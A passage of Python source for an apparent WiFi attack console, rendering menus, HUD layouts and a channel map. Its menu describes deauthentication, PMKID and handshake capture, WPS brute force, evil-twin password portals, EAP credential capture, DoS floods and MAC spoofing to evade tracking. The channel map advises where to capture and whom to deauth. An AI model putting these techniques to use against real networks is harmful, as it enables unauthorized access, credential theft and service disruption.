        state.get("band", "bg"), "2.4GHz")
    wd = state["workdir"]
    if len(wd) > 16:
        wd = "…/" + os.path.basename(wd.rstrip("/"))

    gpu, _gdesc = state.get("gpu", (None, ""))
    if tools["hashcat"] and gpu:
        engine = f"{NEON_GREEN}hashcat ● GPU{RESET}"
    elif tools["hashcat"]:
        engine = f"{NEON_YELLOW}hashcat ● CPU{RESET}"
    elif tools["aircrack-ng"]:
        engine = f"{GHOST}aircrack ● CPU{RESET}"
    else:
        engine = f"{RED}no engine{RESET}"

    posture = state.get("posture")
    pbadge = (f" {GHOST}·{RESET} {NEON_YELLOW}SILENT{RESET}" if posture == "silent"
              else f" {GHOST}·{RESET} {NEON_GREEN}ACTIVE{RESET}"
              if posture == "active" else "")
    if offline:
        live = f"{NEON_YELLOW}◇ OFFLINE{RESET}"
    elif is_mrrobot():
        live = f"{NEON_PINK}{_glitch('◉ fsociety', 0.10)}{RESET}{pbadge}"
    else:
        live = f"{NEON_GREEN}◉ LIVE{RESET}{pbadge}"
    hud_title = f"// {_glitch('LANCUT', 0.06)}" if is_mrrobot() else "// LANCUT"

    mac, opsec, opsec_exposed = None, None, False
    if not offline:
        mac = get_mac(state["iface"]) or "unknown"
        mon = state.get("_mon")
        # Truth from the monitor object: did a spoof actually TAKE? (A vendor-OUI
        # MAC has no 02: bit, so the old _is_laa proxy would wrongly read it as
        # exposed — we trust mon.spoofed, and keep _is_laa as a fallback.)
        spoofed = bool(getattr(mon, "spoofed", False)) or _is_laa(mac)
        if spoofed:
            desc = getattr(mon, "spoof_desc", "") if mon else ""
            tail = f" {GHOST}· {desc}{RESET}" if desc else ""
            opsec = f"{NEON_GREEN}● MAC spoofed{RESET}{tail}"
        elif not state.get("random_mac"):
            opsec = f"{NEON_YELLOW}● real MAC (randomize off){RESET}"
            opsec_exposed = True
        else:
            opsec = f"{RED}● REAL MAC EXPOSED{RESET}"
            opsec_exposed = True
    # Honesty/OPSEC guardrail: the operator may hide the OPSEC row for a cleaner
    # look, but NEVER when the real MAC is actually on air — hiding "REAL MAC
    # EXPOSED" is exactly the dangerous case the no-fake rule forbids.
    show_opsec = bool(state.get("show_opsec", True)) or opsec_exposed

    # ── menu spec (built once; lit/greyed resolved here, honestly) ──
    hc = tools["hashcat"] or tools["aircrack-ng"]
    wps_ready = tools.get("wash") and (tools.get("reaver") or tools.get("bully"))

    active = bool(state.get("active"))

    def it(key, label, short, note, lit=True, injonly=False, star=False):
        miss = missing_caps(state, key)
        if offline and key in RF_KEYS:
            lit, note = False, "needs monitor-mode adapter"
        elif miss and not offline:
            lit = False
            note = "card can't: " + ", ".join(CAP_LABEL.get(c, c) for c in miss)
        elif injonly and inj is False:
            lit, note = False, "needs injection — new USB adapter"
        # Verbose copy (the 'lots of words' layouts) comes from FUNC_HELP:
        # (title, does, how, needs, opsec). Falls back to the short note.
        fh = FUNC_HELP.get(key)
        # Live on-air loudness. Offline mode transmits nothing at all, so a
        # radio action there is honestly silent (it can't run); otherwise use
        # the real level for the card + active-probe setting.
        nlvl = 0 if (offline and key in RF_KEYS) else _noise_level(key, inj,
                                                                   active)
        return {"key": key, "label": label, "short": short, "note": note,
                "lit": bool(lit), "star": star, "noise": nlvl,
                "long": fh[1] if fh else note,
                "how": fh[2] if fh else "",
                "needs": fh[3] if fh else "",
                "opsec_note": fh[4] if fh else ""}

    menu = [
        ("RECON", "find your targets", [
            it("1", "Scan networks", "scan", "map nearby WiFi + live clients"),
            it("4", "Card check", "card",
               "monitor · injection · channels + adapter advice"),
            it("i", "What I need", "needs",
               "what's blocked now + the adapter/tool that unlocks it"),
            it("f", "Switch adapter", "swap",
               "hot-swap to another radio — no restart"),
            it("u", "Inspect target", "inspect",
               "full intel + recommended attack path"),
            it("m", "Channel map", "chan",
               "spectrum by channel/band — where targets cluster"),
            it("h", "Probe harvest", "probes",
               "SSIDs nearby devices are searching for (passive)"),
        ]),
        ("ATTACK", "grab a capture", [
            it("y", "Auto-pwn", "autopwn",
               "one key: PMKID/handshake → crack, every target", lit=hc,
               star=True),
            it("z", "Silent capture", "silent",
               "zero-TX · one target or wide-net · max OPSEC", lit=hc,
               star=True),
            it("a", "Auto-attack", "auto",
               "one key: capture→crack (one target or batch all)", lit=hc),
            it("2", "Capture handshake", "capture",
               "passive: wait for a device to reconnect" if inj is False
               else "deauth a client, catch WPA auth"),
            it("3", "Deauth", "deauth", "kick a client, AP, or whole area",
               injonly=True),
            it("5", "PMKID capture", "pmkid",
               "clientless — no victim needed" if tools["hcxdumptool"]
               else "install hcxdumptool to enable",
               lit=tools["hcxdumptool"], injonly=True),
            it("p", "WPS attack", "wps",
               "Pixie · computed/default PINs · brute · reaver+bully"
               if wps_ready else "install reaver + pixiewps (+ bully)",
               lit=wps_ready, injonly=True),
            it("e", "Evil Twin", "twin",
               "rogue AP + portal → password → auto-connect", injonly=True),
            it("0", "Enterprise EAP", "eap",
               "802.1X rogue AP → capture EAP creds (hostapd-wpe)"
               if shutil.which("hostapd-wpe") else "install hostapd-wpe",
               lit=bool(shutil.which("hostapd-wpe")), injonly=True),
            it("7", "mdk4 toolkit", "mdk4",
               "strong deauth · beacon flood · auth DoS (authorized)"
               if shutil.which("mdk4") else "install mdk4",
               lit=bool(shutil.which("mdk4")), injonly=True),
        ]),
        ("CRACK", "recover the key", [
            it("d", "Crack lab", "lab",
               "benchmark · masks · combinator · john · ISP weak-PSK", lit=hc),
            it("x", "Smart crack", "smart",
               "auto best-first pipeline (or manual wordlists)", lit=hc),
            it("b", "Crack all", "crackall",
               "crack every in-scope AP you have a capture for", lit=hc),
            it("v", "Verify capture", "verify", "is this handshake crackable?"),
            it("6", "Convert → hashcat", "conv",
               "make GPU-ready .hc22000" if tools["hcxpcapngtool"]
               else "install hcxtools to enable", lit=tools["hcxpcapngtool"]),
            it("g", "Forge wordlist", "forge",
               "build a list from a target profile"),
            it("w", "Wordlists", "lists", "browse password lists on disk"),
            it("r", "Results", "results", "show WiFi keys you've cracked"),
            it("8", "List captures", "caps", "saved .cap / .pcapng files"),
        ]),
        ("ENGAGE", "scope & reporting", [
            it("c", "Scope", "scope", "lock to the targets you choose"),
            it("o", "Report", "report", "export HTML + txt/CSV deliverable"),
        ]),
        ("SYSTEM", "", [
            it("n", "Noise map", "noise",
               "how loud every function is on air · OPSEC"),
            it("9", "History", "hist",
               "timestamped log of every attack you've run"),
            it("j", "New identity", "newid",
               "roll a fresh spoofed MAC right now"),
            it("k", "Panic / kill", "panic",
               "drop monitor · restore MAC · kill attacks · exit", star=True),
            it("?", "Help", "help", "every function + the methodology"),
            it("s", "Settings", "config", "theme · layout · band · timeouts"),
            it("q", "Quit", "quit", "restore the card and exit"),
        ]),
    ]

    # ── live targets, strongest-with-clients first (real scan data) ──
    counts = {}
    for s in state["stations"]:
        counts[s["bssid"].upper()] = counts.get(s["bssid"].upper(), 0) + 1
    wpa = [a for a in state["aps"] if "WPA" in a["privacy"]]
    for a in wpa:
        a["clients"] = counts.get(a["bssid"].upper(), 0)
    wpa.sort(key=lambda a: (a["clients"] > 0, _ap_power(a)), reverse=True)

    return {
        "offline": offline, "live": live, "hud_title": hud_title,
        "inj": inj, "inj_badge": inj_badge, "engine": engine,
        "iface": state["iface"] or "offline", "band": band_name,
        "naps": len(state["aps"]), "ncli": len(state["stations"]),
        "ncap": len(list_captures(state["workdir"])), "wd": wd,
        # opsec resolved to None when hidden (but never hidden while exposed).
        "mac": mac, "opsec": opsec if show_opsec else None,
        "opsec_exposed": opsec_exposed,
        "nscope": len(state.get("scope") or []),
        "menu": menu, "top": wpa,
        # layout knobs the renderers read:
        "density": state.get("density", "comfortable"),
        "show_targets": bool(state.get("show_targets", True)),
        "animate": bool(state.get("animate", True)),
        "collapsed": list(state.get("collapsed", [])),   # folded menu sections
    }


# ── the layouts ──────────────────────────────────────────────────────────────
def _lay_classic(m):
    """The original framed HUD."""
    _top(m["hud_title"], m["live"])

    def srow(label, value, right=""):
        _row(f"{GRID}▸{RESET} {GHOST}{label:<10}{RESET}{value}", right)
    srow("interface", f"{NEON_CYAN}{BOLD}{m['iface']}{RESET} "
         f"{GHOST}· {m['band']}{RESET}",
         f"{GHOST}injection {RESET}{m['inj_badge']}")
    srow("networks", f"{NEON_GREEN}{m['naps']}{RESET} APs {GHOST}·{RESET} "
         f"{NEON_GREEN}{m['ncli']}{RESET} clients",
         f"{NEON_YELLOW}{m['ncap']}{RESET} {GHOST}captures{RESET}")
    srow("crack", m["engine"], f"{GHOST}out {m['wd']}{RESET}")
    if m["opsec"]:
        srow("opsec", f"{GHOST}{m['mac']}{RESET}", m["opsec"])
    if m["nscope"]:
        srow("scope", f"{NEON_YELLOW}{m['nscope']} target(s) in scope{RESET}",
             f"{GHOST}out-of-scope blocked{RESET}")
    for title, hint, items in m["menu"]:
        _sep()
        if title != "SYSTEM":
            _bar_row(title, hint)
        for item in items:
            _item_row(item)
    _bot()
    _draw_top_targets_block(m)


def _lay_hairline(m):
    """Frameless, detailed single column — one clean hairline rule + full notes."""
    W = _layw()
    print("  " + _lpad(" " + _wordmark(), W - _vlen(m["live"])) + m["live"])
    _hair()
    print()
    for row in _hdr_rows(m, W):
        print("  " + row)
    _rule()
    for row in _menu_detail_rows(m, W):
        print("  " + row if row else "")
    _draw_top_targets_block(m)


def _meter(frac, width, color):
    """A solid block gauge: ▕████▁▁▏ filled to `frac` of `width`."""
    frac = max(0.0, min(1.0, frac))
    fill = int(round(frac * width))
    return (f"{GHOST}▕{RESET}{color}{'█' * fill}{RESET}"
            f"{GHOST}{'▁' * (width - fill)}▏{RESET}")


def _braille_bar(frac, width):
    """A braille-dot gauge: ⣿⣿⣿⠒⠒ filled to `frac` of `width`."""
    frac = max(0.0, min(1.0, frac))
    full = int(round(frac * width))
    return "⣿" * full + "⠒" * (width - full)


def _sig_frac(power):
    try:
        p = int(str(power))
    except (ValueError, TypeError):
        return 0.0, -90
    return max(0.0, min(1.0, (p + 90) / 60.0)), p


def _bg(r, g, b):
    return "" if not _TTY else f"\x1b[48;2;{r};{g};{b}m"


def _seg(text, fg, bg):
    """A solid neon 'tab' segment for the powerline layout."""
    return f"{_bg(*bg)}{_rgb(*fg)}{BOLD} {text} {RESET}"


def _lay_zen(m):
    """Super-minimal: no frame, no section bars, lowercase — but EVERY function
    still shows exactly what it does (its one-line description, aligned)."""
    W, COL = _layw(), 24
    injtok = (f"{NEON_GREEN}inject✓{RESET}" if m["inj"] is True
              else f"{NEON_YELLOW}rx-only{RESET}" if m["inj"] is False
              else f"{GHOST}inject?{RESET}")
    print(f"  {NEON_CYAN}{BOLD}lancut{RESET}   {m['live']}")
    tele = (f"{GHOST}{m['iface']} · {m['band']} · {RESET}{injtok} "
            f"{GHOST}· {RESET}{m['engine']}")
    print(f"  {tele}")
    if m["opsec"]:
        print(f"  {m['opsec']} {GHOST}{m['mac']}{RESET}")
    for title, hint, items in m["menu"]:
        print(f"\n  {GHOST}{title.lower()}{RESET}")
        for x in items:
            key = (f"{NEON_CYAN}{BOLD}{x['key']}{RESET}" if x["lit"]
                   else f"{GHOST}{x['key']}{RESET}")
            lbl = x["label"].lower()
            lbl = lbl if x["lit"] else f"{GHOST}{lbl}{RESET}"
            star = (f" {NEON_YELLOW}★{RESET}" if x.get("star") and x["lit"]
                    else "")
            left = f"    {key}  {lbl}{star}"
            avail = W - COL - 1
            raw = x["note"]
            if len(raw) > avail:
                raw = raw[:max(1, avail - 1)] + "…"
            col = GHOST if x["lit"] else RED
            print(_lpad(left, COL) + f"  {col}{raw}{RESET}")


def _lay_flow(m):
    """Flow: a clean bracketed-key layout — uppercase section arrows, [key] caps,
    honest loudness dot per action, notes aligned right. Distinct from zen's
    lowercase minimalism; every function still shows what it does."""
    W, COL = _layw(), 26
    injtok = (f"{NEON_GREEN}inject✓{RESET}" if m["inj"] is True
              else f"{NEON_YELLOW}rx-only{RESET}" if m["inj"] is False
              else f"{GHOST}inject?{RESET}")
    print(f"  {NEON_PINK}{BOLD}◢ LANCUT{RESET}  {m['live']}   {GHOST}{m['iface']} · "
          f"{m['band']}{RESET} · {injtok} {GHOST}·{RESET} {m['engine']}")
    if m["opsec"]:
        print(f"  {m['opsec']} {GHOST}{m['mac']}{RESET}")
    for title, hint, items in m["menu"]:
        print(f"\n  {NEON_CYAN}▸ {BOLD}{title}{RESET}"
              + (f"  {GHOST}{hint}{RESET}" if hint else ""))
        for x in items:
            glyph, _w, ncol = _noise_badge(x["noise"])
            dot = f"{ncol}{glyph}{RESET}"
            key = (f"{NEON_CYAN}{BOLD}[{x['key']}]{RESET}" if x["lit"]
                   else f"{GHOST}[{x['key']}]{RESET}")
            lbl = x["label"] if x["lit"] else f"{GHOST}{x['label']}{RESET}"
            star = (f" {NEON_YELLOW}★{RESET}" if x.get("star") and x["lit"] else "")
            left = f"    {dot} {key} {lbl}{star}"
            raw = x["note"]
            avail = W - COL - 1
            if len(raw) > avail:
                raw = raw[:max(1, avail - 1)] + "…"
            col = GHOST if x["lit"] else RED
            print(_lpad(left, COL) + f"  {col}{raw}{RESET}")


def _sweep_rule(w, animate, c1=None, c2=None):
    """A heavy gradient rule that, when animated, draws in left→right in one quick
    pass (≈0.2s, TTY-only). Decorative — no data. Falls back to an instant rule."""
    t = THEMES[CURRENT_THEME]
    c1 = c1 or t[2]
    c2 = c2 or t[1]
    if animate and _TTY:
        step = max(1, w // 12)
        for i in range(step, w, step):
            sys.stdout.write("\r  " + _gradient_line("━" * i, c1, c2))
            sys.stdout.flush()
            time.sleep(0.016)
        sys.stdout.write("\r  " + _gradient_line("━" * w, c1, c2) + "\n")
        sys.stdout.flush()
    else:
        print("  " + _gradient_line("━" * w, c1, c2))


def _section_bar(label, hint, w):
    """A colour section header with a trailing gradient rule:
    ┣━ LABEL · hint ━━━━━━━━. Line + colour, consistent across the layout."""
    t = THEMES[CURRENT_THEME]
    head = f"{NEON_PURPLE}┣━ {RESET}{NEON_CYAN}{BOLD}{label}{RESET}"
    if hint:
        head += f" {GHOST}· {hint}{RESET}"
    rule_len = max(2, w - _vlen(head) - 1)
    return head + " " + _gradient_line("━" * rule_len, t[6], t[2])


def _lay_console(m):
    """Mid-detail HUD: gradient wordmark, an animated header rule, a right-aligned
    status block, colour section bars, every action with its note, and inline live
    targets. The sweet spot between the minimal and the field-manual layouts."""
    W = _layw()
    print("  " + _lpad(" " + _wordmark(), W - _vlen(m["live"])) + m["live"])
    _sweep_rule(W, m.get("animate", True))
    _space(m)
    for row in _hdr_rows(m, W):
        print("  " + row)
    print("  " + _noise_legend())
    for title, hint, items in m["menu"]:
        print()
        print("  " + _section_bar(title, hint, W))
        for x in items:
            key = (f"{NEON_CYAN}{BOLD}{x['key']}{RESET}" if x["lit"]
                   else f"{GHOST}{x['key']}{RESET}")
            glyph, _w, ncol = _noise_badge(x["noise"])
            mark = f"{ncol}{glyph}{RESET}"       # loudness dot (OPSEC at a glance)
            lbl = x["label"] if x["lit"] else f"{GHOST}{x['label']}{RESET}"
            star = (f" {NEON_YELLOW}★{RESET}" if x.get("star") and x["lit"]
                    else "")
            left = f" {mark} {key}  {lbl}{star}"
            avail = W - _vlen(left) - 1
            raw = x["note"]
            if len(raw) > avail:
                raw = raw[:max(1, avail - 1)] + "…"
            col = GHOST if x["lit"] else RED
            print("  " + _lpad(left, W - len(raw)) + f"{col}{raw}{RESET}")
    if m["show_targets"] and m["top"]:
        print()
        n = len(m["top"])
        print(f"  {NEON_PINK}▌{RESET} {NEON_CYAN}TOP TARGETS{RESET} "
              f"{GHOST}· strongest first · {n} seen{RESET}")
        for a in m["top"][:3]:
            print(f"    {_target_full(a)}")


# Per-section accent hue + icon — the whole point of the flagship layout: each
# section wears its own colour so the eye jumps straight to the group it wants.
_AURORA_SECT = {
    "RECON":  "◉", "ATTACK": "▲", "CRACK": "◆", "ENGAGE": "■", "SYSTEM": "⚙",
}
# Solid-ribbon background hues per section for the Aurora Nova layout (TTY only).
_ACCENT_RGB = {
    "RECON": (34, 211, 238), "ATTACK": (244, 114, 182), "CRACK": (52, 211, 153),
    "ENGAGE": (250, 204, 21), "SYSTEM": (167, 139, 250),
}


def _aurora_accents():
    """Live section→accent map (read at call time so it tracks the theme)."""
    return {"RECON": NEON_CYAN, "ATTACK": NEON_PINK, "CRACK": NEON_GREEN,
            "ENGAGE": NEON_YELLOW, "SYSTEM": NEON_PURPLE}


def _lay_aurora(m):
    """Flagship HUD — colour-coded sections for fast navigation. Each section
    carries its own accent hue + icon (RECON/ATTACK/CRACK/ENGAGE/SYSTEM), hotkeys
    sit in an aligned gutter, every action keeps its honest on-air loudness dot,
    and live targets are shown inline. The default look."""
    W = _layw()
    print("  " + _lpad(" " + _wordmark(), W - _vlen(m["live"])) + m["live"])
    _sweep_rule(W, m.get("animate", True))
    _space(m)
    for row in _hdr_rows(m, W):
        print("  " + row)
    print("  " + _noise_legend())

    accents = _aurora_accents()
    collapsed = set(m.get("collapsed", []))
    for title, hint, items in m["menu"]:
        acc = accents.get(title, NEON_CYAN)
        icon = _AURORA_SECT.get(title, "◉")
        tog = "/" + title[0].lower()          # collapse toggle: /r /a /c /e /s
        is_col = title in collapsed
        arrow = "▸" if is_col else "▾"         # ▸ folded · ▾ open
        print()
        head = (f"{acc}{arrow} {icon}{RESET} {acc}{BOLD}{title}{RESET}")
        # Right side: when open show the hint; when folded show the hidden count.
        # Always show the toggle token so it's discoverable.
        rtxt = (f"{len(items)} hidden" if is_col else hint) or ""
        right = f"{GHOST}{rtxt} · {NEON_CYAN}{tog}{GHOST}{RESET}"
        mid = max(2, W - _vlen(head) - _vlen(right) - 2)
        line = "  " + head + " " + f"{GRID}{'─' * mid}{RESET} " + right
        print(line)
        if is_col:                             # folded — show nothing but the header
            continue
        for x in items:
            glyph, _w, ncol = _noise_badge(x["noise"])
            dot = f"{ncol}{glyph}{RESET}"          # honest loudness (OPSEC)
            if x["lit"]:
                key = f"{acc}{BOLD}{x['key']}{RESET}"   # keycap in section hue
                lbl = x["label"]
            else:
                key = f"{GHOST}{x['key']}{RESET}"
                lbl = f"{GHOST}{x['label']}{RESET}"
            star = (f" {NEON_YELLOW}★{RESET}" if x.get("star") and x["lit"]
                    else "")
            left = f"  {dot} {key}  {lbl}{star}"
            # Compact density = a clean menu: available actions are just
            # dot·key·label (descriptions live in Help ? / Inspect u). A BLOCKED
            # action still shows its one-line reason, so nothing important hides.
            if m.get("density") == "compact" and x["lit"]:
                print("  " + left)
                continue
            # Comfortable: label sits in an aligned gutter, then a hair-line
            # divider, then the function's one-line description — so every action
            # explains itself in a clean two-column read.
            raw = x["note"]
            labelcol = min(32, max(22, W - 40))    # where the description column starts
            avail = max(8, W - labelcol - 3)       # room for the note after the divider
            if len(raw) > avail:
                raw = raw[:max(1, avail - 1)] + "…"
            col = GHOST if x["lit"] else RED
            print("  " + _lpad(left, labelcol)
                  + f"{GHOST}│{RESET} {col}{raw}{RESET}")
    if m["show_targets"] and m["top"]:
        print()
        n = len(m["top"])
        print(f"  {NEON_PINK}◆{RESET} {NEON_CYAN}{BOLD}TARGETS{RESET} "
              f"{GHOST}· strongest first · {n} seen{RESET}")
        for a in m["top"][:4]:
            print(f"    {_target_full(a)}")


LAYOUTS = {
    "aurora":   (_lay_aurora,   "flagship — colour-coded sections, animated ✦"),
    "console":  (_lay_console,  "mid-detail HUD — clean section lines, animated ✦"),
    "classic":  (_lay_classic,  "framed HUD — the original boxed look"),
    "hairline": (_lay_hairline, "frameless — detailed single column"),
    "zen":      (_lay_zen,      "super-minimal — just the essentials"),
    "flow":     (_lay_flow,     "bracketed keys · section arrows · loudness dots"),
}
# Order shown in the picker: flashiest → cleanest → minimal.
LAYOUT_ORDER = ["aurora", "console", "classic", "hairline", "zen", "flow"]


# Layouts that draw their own live targets (inline or via the shared block).
# Every OTHER layout gets the shared TOP-TARGETS block appended centrally, so no
# layout silently drops real scan results — except zen, kept deliberately bare.
_TARGET_SELF = {"classic", "hairline", "zen", "console", "aurora", "flow"}


OPSEC_JITTER = False      # live timing-jitter flag, synced from settings by panel()


def _panel_body(state, m):
    """Print the WHOLE panel view except the input prompt — the active layout plus
    the shared footer. Used by BOTH the typed panel() and the mouse navigator so
    they are visually IDENTICAL (the original look is preserved when clicking is on)."""
    global _LAY_W, OPSEC_JITTER
    OPSEC_JITTER = bool(state.get("jitter", False))          # drive _opsec_jitter()
    _LAY_W = int(state.get("layout_width", LAY_W) or LAY_W)   # drive _layw()
    name = state.get("layout", "classic")
    render = LAYOUTS.get(name, LAYOUTS["classic"])[0]
    render(m)
    if name not in _TARGET_SELF:
        _draw_top_targets_block(m)
    if state.get("injection") is False and not m["offline"]:
        _bw = max(28, (_layw() if callable(globals().get("_layw"))
                       else PANEL_W) - 4)
        print(f"\n  {NEON_YELLOW}▸ this card is RX-only{RESET} "
              f"{GHOST}— passive capture + cracking work now;{RESET}")
        for _bl in _wrap("deauth · WPS · PMKID need an injection-capable USB "
                         "adapter (RTL8812AU / AR9271 / MT7612U)", _bw):
            print(f"    {GHOST}{_bl}{RESET}")
    sug_key, sug_txt = _suggestion(state)
    _sugw = _layw() if callable(globals().get("_layw")) else PANEL_W
    _sug_lines = _wrap(sug_txt, max(28, _sugw - 6)) or [""]
    print(f"\n  {NEON_GREEN}▶ suggested:{RESET} "
          f"{NEON_CYAN}{BOLD}{sug_key}{RESET} {GHOST}— {_sug_lines[0]}{RESET}")
    for _extra in _sug_lines[1:]:
        print(f"    {GHOST}{_extra}{RESET}")
    if not m["offline"]:
        print(f"  {NEON_CYAN}▸{RESET} {caps_badges(state)}")
    _toast = state.pop("_toast", None)        # one-shot on-the-fly confirmation
    if _toast:
        print(f"  {NEON_YELLOW}✦ {_toast}{RESET}  "
              f"{GHOST}(t = theme · l = layout){RESET}")
    if is_mrrobot():
        print(f"  {_glitch_bar(60)}")


def panel(state):
    """Draw the main control panel (typed) and return the chosen action key."""
    _clear_screen()
    m = _panel_model(state)
    _panel_body(state, m)
    host = "fsociety" if is_mrrobot() else "wpa-panel"
    prompt = (f"{NEON_GREEN}┌─[{RESET}{NEON_PINK}root{RESET}"
              f"{NEON_GREEN}@{RESET}{NEON_CYAN}{host}{RESET}"
              f"{NEON_GREEN}]{RESET}\n"
              f"{NEON_GREEN}└─▶{RESET} ")
    _mouse_off()                 # classic prompt never receives mouse-click bytes
    try:
        return input(prompt).strip().lower()
    except EOFError:
        return "q"


# Reference: the 802.11 channel plan, so the Channel map labels DFS / overlap
# honestly (real regulatory facts, not guesses).
_DFS_5GHZ = set(range(52, 65)) | set(range(100, 145))   # channels needing DFS
_CLEAN_24 = {1, 6, 11}                                   # non-overlapping 2.4 GHz


def do_channels(state):
    """Channel map — how the spectrum around you is really used, by channel and
    band: AP count, how many are crackable, clients, strongest signal, and a
    congestion bar. Read-only (zero TX). Shows where your targets cluster so you
    know which channel to park a capture on and which bands are busy."""
    if not state.get("aps"):
        warn("no scan yet — running one first")
        do_scan(state)
        if not state.get("aps"):
            return

    # clients per AP (real association counts from the scan)
    cli = {}
    for s in state["stations"]:
        cli[s["bssid"].upper()] = cli.get(s["bssid"].upper(), 0) + 1

    # bucket APs by (band, channel) using the honest band_of (verified 6 GHz tag
    # or real channel number — never a guess).
    chans = {}
    for a in state["aps"]:
        ch = str(a.get("channel", "")).strip()
        if not ch.isdigit():
            continue
        band = band_of(a)
        key = (band, int(ch))
        d = chans.setdefault(key, {"aps": 0, "crack": 0, "cli": 0, "pw": -999})
        d["aps"] += 1
        if classify_security(a)["psk_crackable"]:
            d["crack"] += 1
        d["cli"] += cli.get(a["bssid"].upper(), 0)
        d["pw"] = max(d["pw"], _ap_power(a))

    if not chans:
        warn("no APs with a known channel yet — run a scan first")
        ask("press Enter to return to the panel", default="")
        return

    busiest = max(c["aps"] for c in chans.values())
    band_label = {"2.4": "2.4 GHz", "5": "5 GHz", "6": "6 GHz", "?": "unknown"}
    band_col = {"2.4": NEON_GREEN, "5": NEON_CYAN, "6": NEON_YELLOW, "?": GHOST}
    order = {"2.4": 0, "5": 1, "6": 2, "?": 3}

    print(f"\n  {NEON_PINK}▌{RESET} {NEON_CYAN}CHANNEL MAP{RESET} "
          f"{GHOST}— {len(state['aps'])} APs across "
          f"{len(chans)} channel(s){RESET}")
    print(f"    {BOLD}{'CH':>3} {'BAND':<8} {'APs':>3} {'CRACK':>5} "
          f"{'CLI':>3} {'SIGNAL':>7}  OCCUPANCY{RESET}")

    last_band = None
    for (band, ch) in sorted(chans, key=lambda k: (order.get(k[0], 9), k[1])):
        d = chans[(band, ch)]
        if band != last_band:
            last_band = band
            print(f"  {band_col.get(band, GHOST)}{'─' * 2} "
                  f"{band_label.get(band, band)} {'─' * 28}{RESET}")
        barlen = int(12 * d["aps"] / busiest) if busiest else 0
        bar = f"{band_col.get(band, GHOST)}{'█' * barlen}{RESET}" \
              f"{GRID}{'·' * (12 - barlen)}{RESET}"
        # Honest annotations: DFS (radar-shared) on 5 GHz, clean 2.4 GHz channels.
        note = ""
        if band == "5" and ch in _DFS_5GHZ:
            note = f"  {GHOST}DFS{RESET}"
        elif band == "2.4" and ch in _CLEAN_24:
            note = f"  {GHOST}clean{RESET}"
        crack = f"{NEON_GREEN}{d['crack']:>5}{RESET}" if d["crack"] else \
            f"{GHOST}{d['crack']:>5}{RESET}"
        cl = f"{NEON_GREEN}{d['cli']:>3}{RESET}" if d["cli"] else \
            f"{GHOST}{d['cli']:>3}{RESET}"
        print(f"    {ch:>3} {band_label.get(band, band):<8} {d['aps']:>3} "
              f"{crack} {cl} {_dbm(d['pw']):>6}{GHOST}dBm{RESET}  {bar}{note}")

    # Honest guidance from the real data: where the crackable targets cluster and
    # where the clients are (best channel to park a capture on).
    best_crack = max(chans.items(), key=lambda kv: (kv[1]["crack"], kv[1]["cli"]))
    best_cli = max(chans.items(), key=lambda kv: (kv[1]["cli"], kv[1]["crack"]))
    bands_seen = sorted({b for b, _ in chans}, key=lambda b: order.get(b, 9))
    print()
    print(f"  {GHOST}bands in range:{RESET} " + "  ".join(
        f"{band_col.get(b, GHOST)}{band_label.get(b, b)}{RESET}"
        for b in bands_seen))
    if best_crack[1]["crack"]:
        bk = best_crack[0]
        ok(f"most crackable targets: channel {bk[1]} "
           f"({band_label.get(bk[0], bk[0])}) — {best_crack[1]['crack']} "
           f"crackable AP(s)")
    if best_cli[1]["cli"]:
        ck = best_cli[0]
        info(f"most clients (fastest handshake): channel {ck[1]} "
             f"({band_label.get(ck[0], ck[0])}) — {best_cli[1]['cli']} client(s)")

    # ── NETWORK TOPOLOGY: same-name BSSIDs folded into one logical network ──
    # A home/office "network" is usually several radios sharing one name —
    # 2.4+5 GHz band-steering, mesh satellites, or an extender. Grouping them
    # shows the real shape and which whole network is busiest, and tells you a
    # band-steered twin lets you capture on the easier (2.4 GHz) radio.
    groups = group_networks(state["aps"], state["stations"])
    multi = [g for g in groups if len(g["members"]) > 1]
    if multi:
        bcol = {"2.4": NEON_GREEN, "5": NEON_CYAN, "6": NEON_YELLOW, "?": GHOST}
        kcol = {"band-steer": NEON_CYAN, "mesh/extender": NEON_YELLOW}
        print(f"\n  {NEON_PINK}▌{RESET} {NEON_CYAN}NETWORK TOPOLOGY{RESET} "
              f"{GHOST}— {len(multi)} multi-radio network(s) "
              f"(same name = one network){RESET}")
        for g in multi[:12]:
            bands = "+".join(f"{bcol.get(b, GHOST)}{b}{RESET}"
                             for b in sorted(g["bands"] - {"?"})) or "?"
            vend = next(iter(g["vendors"]), "")
            kc = kcol.get(g["kind"], GHOST)
            cl = (f"{NEON_GREEN}{g['clients']}c{RESET}" if g["clients"]
                  else f"{GHOST}0c{RESET}")
            print(f"    {NEON_PINK}{str(g['essid'])[:22]:<22}{RESET} "
                  f"{kc}{g['kind']:<13}{RESET} {len(g['members'])} radios "
                  f"{bands:<6} {cl}  {GHOST}{vend[:16]}{RESET}")
            for m in sorted(g["members"], key=_ap_power, reverse=True):
                print(f"       {GHOST}└ {m.get('bssid', '?')}  "
                      f"{bcol.get(band_of(m), GHOST)}{band_label.get(band_of(m), '?')[:5]:<5}"
                      f"{RESET} ch{_chan_num(m):>3}  {_dbm(m.get('power'))}"
                      f"{GHOST}dBm  {_sec_tag(m)}{RESET}")
        if len(multi) > 12:
            print(f"    {GHOST}… {len(multi) - 12} more multi-radio network(s)"
                  f"{RESET}")
        print(f"    {GHOST}band-steer = one router on 2.4+5(+6); capture on the "
              f"2.4 GHz radio (farther reach, easier). mesh/extender = multiple "
              f"nodes — deauth the node your client is actually on.{RESET}")

    ask("press Enter to return to the panel", default="")


def do_scan(state):
    # OPSEC: optionally roll a fresh spoofed MAC before each scan so a watcher
    # can't tie successive sweeps to one identity. Real — re-spoofs the card.
    if (state.get("mac_rotate") == "scan" and not state.get("offline")
            and state.get("_mon")):
        newmac = state["_mon"].respoof()
        if newmac:
            ok(f"rotated identity for this scan → {BOLD}{newmac}{RESET} "
               f"{GHOST}({state['_mon'].spoof_desc}){RESET}")
    # AUTO range: pick the profile from what's already on the map before planning.
    if state.get("auto_range"):
        picked = _auto_range_profile(state, state.get("aps"))
        if picked:
            info(f"auto-range → {BOLD}{picked}{RESET} "
                 f"{GHOST}(tuned to current conditions){RESET}")
    # ── one-Enter plan from your settings, or 'e' to tune every value ──
    band_name = {"bg": "2.4GHz", "a": "5GHz", "abg": "2.4+5GHz", "6": "6GHz",
                 "all": "2.4+5+6GHz"}.get(state.get("band", "bg"), "2.4GHz")
    secs = int(state["scan_secs"])
    per_ch = int(state["dwell"])
    active = bool(state["active"])
    print(noise_line("1", state))
    plan = (f"{secs}s scan · dwell {per_ch}s · "
            f"{'ACTIVE probe' if active else 'passive'} · "
            f"{max(1, int(state.get('scan_passes', 1)))} pass(es) · {band_name}")
